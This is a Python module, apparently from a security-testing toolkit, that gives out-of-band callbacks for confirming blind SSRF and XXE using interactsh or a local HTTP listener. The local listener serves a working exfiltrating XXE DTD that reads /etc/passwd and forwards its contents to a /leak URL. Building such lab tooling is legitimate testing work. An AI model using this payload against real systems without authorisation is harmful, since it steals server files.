#!/usr/bin/env python3
"""oob.py - generic out-of-band callback layer backed by interactsh-client.

Usage:
    with OOB(server="oast.pro") as oob:
        token = oob.token("ssrf")
        url = oob.url(token)          # http://<payload>/<token>
        host = oob.host(token)        # <token>.<payload> (DNS)
        ... send url/host as the payload ...
        hit = oob.wait(token, timeout=15)
        if hit: ... confirmed ...

The client is optional: if the binary or registration fails, `start()` raises
and callers degrade to "probe sent, unconfirmed".
"""
import json
import os
import secrets
import subprocess
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import urlsplit


class OOBError(RuntimeError):
    pass


def _safe_label(label):
    return "".join(c for c in str(label) if c.isalnum() or c in "-_")[:20]


class LocalOOB:
    """Local HTTP callback listener for blind XXE/SSRF lab validation.

    Unlike :class:`OOB` this needs no external service: it binds a small HTTP
    server and records every request it receives. The advertised base URL can
    differ from the bind address when the target runs in a container
    (for example ``host.docker.internal``).

    Tokens ending in ``-dtd`` are answered with a small external DTD that reads
    ``file:///etc/passwd`` and forwards it to ``/leak?<contents>`` so a target
    that resolves external parameter entities produces a second, data-bearing
    callback.
    """

    def __init__(self, bind="0.0.0.0", port=0, advertise=None, poll=0.2):
        self.bind = bind
        self.port = int(port)
        self.advertise = advertise
        self.poll = max(0.05, float(poll))
        self.payload = None
        self._server = None
        self._thread = None
        self._records = []
        self._lock = threading.Lock()

    def _dtd_for(self, path):
        """Return an exfiltrating DTD for a ``*-dtd`` token, else None."""
        token = path.strip("/").split("/")[0]
        if not token.endswith("-dtd"):
            return None
        base = (self.advertise or "").rstrip("/")
        return (
            '<!ENTITY % file SYSTEM "file:///etc/passwd">\n'
            '<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM '
            f"'{base}/leak?{token}=%file;'>\">\n"
            '%eval;\n%exfil;\n'
        ).encode()

    def start(self):
        outer = self

        class Handler(BaseHTTPRequestHandler):
            def _handle(self, with_body):
                length = int(self.headers.get("Content-Length") or 0)
                body = self.rfile.read(length) if with_body and length else b""
                with outer._lock:
                    outer._records.append({
                        "method": self.command,
                        "path": self.path,
                        "headers": dict(self.headers),
                        "body": body[:4096].decode("utf-8", "replace"),
                    })
                dtd = outer._dtd_for(urlsplit(self.path).path)
                if dtd is not None:
                    self.send_response(200)
                    self.send_header("Content-Type", "application/xml")
                    self.send_header("Content-Length", str(len(dtd)))
                    self.end_headers()
                    self.wfile.write(dtd)
                else:
                    self.send_response(200)
                    self.send_header("Content-Type", "text/plain")
                    self.send_header("Content-Length", "2")
                    self.end_headers()
                    self.wfile.write(b"ok")

            def do_GET(self):  # noqa: N802
                self._handle(False)

            def do_POST(self):  # noqa: N802
                self._handle(True)

            def log_message(self, *args):
                pass

        self._server = ThreadingHTTPServer((self.bind, self.port), Handler)
        self._server.daemon_threads = True
        self.port = self._server.server_address[1]
        host = self.bind if self.bind not in ("0.0.0.0", "::") else "127.0.0.1"
        self.advertise = (self.advertise.rstrip("/") if self.advertise
                          else f"http://{host}:{self.port}")
        self._thread = threading.Thread(target=self._server.serve_forever,
                                        daemon=True)
        self._thread.start()
        self.payload = urlsplit(self.advertise).netloc
        return self.payload

    def token(self, label="probe"):
        return f"{_safe_label(label)}-{secrets.token_hex(6)}"

    def url(self, token):
        if self.advertise is None:
            raise OOBError("OOB not started")
        return f"{self.advertise}/{token}"

    def dtd_url(self, token):
        """URL that serves an exfiltrating DTD for a ``*-dtd`` token."""
        if not str(token).endswith("-dtd"):
            token = f"{token}-dtd"
        return self.url(token)

    def host(self, token):
        if self.advertise is None:
            raise OOBError("OOB not started")
        return urlsplit(self.advertise).netloc

    def interactions(self):
        with self._lock:
            return list(self._records)

    def wait(self, token, timeout=30):
        needle = str(token).lower()
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            for item in self.interactions():
                if needle in json.dumps(item).lower():
                    return item
            time.sleep(self.poll)
        return None

    def close(self):
        self.stop()

    def stop(self):
        if self._server is not None:
            self._server.shutdown()
            self._server.server_close()
            self._server = None
        if self._thread is not None:
            self._thread.join(timeout=2)
            self._thread = None

    def __enter__(self):
        self.start()
        return self

    def __exit__(self, *exc):
        self.stop()
        return False


class OOB:
    def __init__(self, server="oast.pro", binary=None, poll=1,
                 register_timeout=25, workdir=None):
        self.server = server
        self.binary = binary or os.environ.get("INTERACTSH_CLIENT", "interactsh-client")
        self.poll = max(1, int(poll))
        self.register_timeout = register_timeout
        self.workdir = Path(workdir or tempfile.mkdtemp(prefix="oob-", dir="/tmp/opencode"))
        self.payload_file = self.workdir / "payload.txt"
        self.jsonl_path = self.workdir / "interactions.jsonl"
        self.log_path = self.workdir / "client.log"
        self.payload = None
        self.proc = None
        self._offset = 0

    def start(self):
        self.workdir.mkdir(parents=True, exist_ok=True)
        log = open(self.log_path, "w")
        self.proc = subprocess.Popen(
            [self.binary, "-server", self.server, "-json",
             "-o", str(self.jsonl_path), "-pi", str(self.poll),
             "-ps", "-psf", str(self.payload_file), "-duc"],
            stdout=log, stderr=subprocess.STDOUT, text=True)
        deadline = time.monotonic() + self.register_timeout
        while time.monotonic() < deadline:
            if self.payload_file.exists() and self.payload_file.stat().st_size:
                self.payload = self.payload_file.read_text().strip().splitlines()[0]
                if self.payload:
                    return self.payload
            if self.proc.poll() is not None:
                break
            time.sleep(0.5)
        self.stop()
        raise OOBError(f"interactsh registration failed; see {self.log_path}")

    def token(self, label="probe"):
        safe = _safe_label(label)
        return f"{safe}-{secrets.token_hex(6)}"

    def url(self, token):
        if not self.payload:
            raise OOBError("OOB not started")
        return f"http://{self.payload}/{token}"

    def host(self, token):
        if not self.payload:
            raise OOBError("OOB not started")
        return f"{token}.{self.payload}"

    def interactions(self):
        if not self.jsonl_path.exists():
            return []
        out = []
        with open(self.jsonl_path) as fh:
            fh.seek(self._offset)
            for line in fh:
                line = line.strip()
                if not line:
                    continue
                try:
                    out.append(json.loads(line))
                except Exception:  # noqa: BLE001
                    continue
            self._offset = fh.tell()
        return out

    def wait(self, token, timeout=30):
        needle = str(token).lower()
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            for item in self.interactions():
                blob = json.dumps(item).lower()
                if needle in blob:
                    return item
            time.sleep(self.poll)
        return None

    def close(self):
        self.stop()

    def stop(self):
        if self.proc is not None and self.proc.poll() is None:
            self.proc.terminate()
            try:
                self.proc.wait(timeout=5)
            except Exception:  # noqa: BLE001
                self.proc.kill()

    def __enter__(self):
        self.start()
        return self

    def __exit__(self, *exc):
        self.stop()
        return False


if __name__ == "__main__":
    import sys
    with OOB() as o:
        print(o.payload)
        print(o.url("test"))
        print(o.host("test"))
